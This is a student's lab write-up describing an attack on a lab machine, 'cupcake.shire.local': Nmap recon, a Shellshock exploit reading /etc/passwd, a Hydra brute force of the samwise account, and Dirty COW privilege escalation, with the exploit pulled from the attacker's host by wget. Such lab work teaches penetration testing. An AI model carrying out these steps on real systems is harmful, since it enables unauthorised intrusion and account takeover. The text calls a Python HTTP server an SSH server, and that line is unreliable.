**Page contains journal entries and troubleshooting steps for the labs and activities completed in this module.**

## Exploiting Cupcake
Through passive recon, we have discovered that the target organization (SHIRE) is running a webserver that purportedly runs a status application. The target is `cupcake.shire.local` at `10.0.5.23`. For the first piece of this assignment, some active reconnaissance should be done on the target. Mainly, we are looking for services that are running on the machine.

### Determining Services
In order to determine the services running on the machine, we ran this specific Nmap scan, (as well as some other basic ones to start out). 

![image](https://user-images.githubusercontent.com/31737046/134914621-3d8fb336-310c-44b3-9515-7b7a204c0d9c.png)

This informed us that the machine was running an **Apache Server** and **OpenSSH**. Upon browsing to that server, we found a website that was hosting the status of cupcake.

![image](https://user-images.githubusercontent.com/31737046/134914980-cb3e8d84-bffa-40e5-852c-9b0cfe9a53bf.png)

From the version of the Apache that was being used, we were able to use https://vault.centos.org/ and https://rpmfind.net/ to determine the specific version of the Operating System (CentOS 6).

###  Nmap to CSV
In the real world, you are going to want the results of your scans sorted out and kept secure somewhere. Being more organized can lead to increased productivity and just not having to repeat steps that already have been completed. Parsing Nmap information to a CSV can be a really useful tool, and can be accomplished very easily:
1. Install **pip** and **nmaptocsv**
    1. `sudo apt install python3-pip`
    1. `sudo apt install nmaptocsv`
1. Perform your Nmap scan, add in a `-oG <text-file>` flag at the end of the scan.
1. Then export that information to CSV:
    1. `nmaptocsv -i <text-file> -d ","`

### Remote Code Execution
Based on the Operating System version, we were able to determine that this machine was vulnerable to the Shellshock exploit. Information on this can be found [here](https://en.wikipedia.org/wiki/Shellshock_(software_bug)). Using this vulnerability we were able to gather the contents of `/etc/passwd`, the status of the machine, and the results of running `ifconfig`.

![image](https://user-images.githubusercontent.com/31737046/134916593-3a2603a0-6879-473a-8a69-2aee71282142.png)

![image](https://user-images.githubusercontent.com/31737046/134916630-df62bd78-a579-434a-9bc1-d172b5bd5306.png)

![image](https://user-images.githubusercontent.com/31737046/134916638-a904fe83-3572-4fee-9774-46b25e6901d5.png)

### Password and Brute Forcing
Now that we have information regarding the OS version, the SSH service, a possible user account to breach, and the status of the machine. We can begin attempting to brute force into the system. We will do this using the **samwise** user account. 

On our Kali machine, we have access to a few password lists. For this assignment we will use `rockyou.txt`. We will `grep` the contents of this file to be tailored to our user. I `grep`'d my password list using the terms **samwise** and **gamgee**. The outputs of this were both saved to a new text file named `password_list.txt`.

Now using **Hydra**, the account will be brute forced, this can be seen here:

![image](https://user-images.githubusercontent.com/31737046/134918011-f674c93e-bfcb-4f67-9f19-a0fcb357dc9c.png)

With these steps, I was successfully able to brute force my way into the **samwise** account on `cupcake.shire.local`

### Privilege Escalation Exploit
Now that we have a foothold as a valid user, we can attempt to escalate to root. There are other ways then demonstrated here, but this is the one that was used. Follow these steps:

1. Open two shells, one on Kali, and another that has a valid SSH session into `cupcake.shire.local`.
1. We used **searchsploit** to look for valid exploits. 
    1. `searchsploit -m 40839`
1. On **Kali**, start an SSH server using `python3 -m http.server <port>`. 
1. On **cupcake**, use `wget` to grab the exploit file from the Kali machine.
    1. `wget http://10.0.99.100:<port>/40839.c`
1. Now, we can start to run the exploit:
    1. `gcc 40839.c -o cow -lpthreat -lcrypt`
    1. Then set the password you want for the priviledged user.

We should now be able to elevate to the **firefart** user as seen here:

![image](https://user-images.githubusercontent.com/31737046/134920537-c499c65d-2975-4b78-ba2a-e0a2905521c2.png)
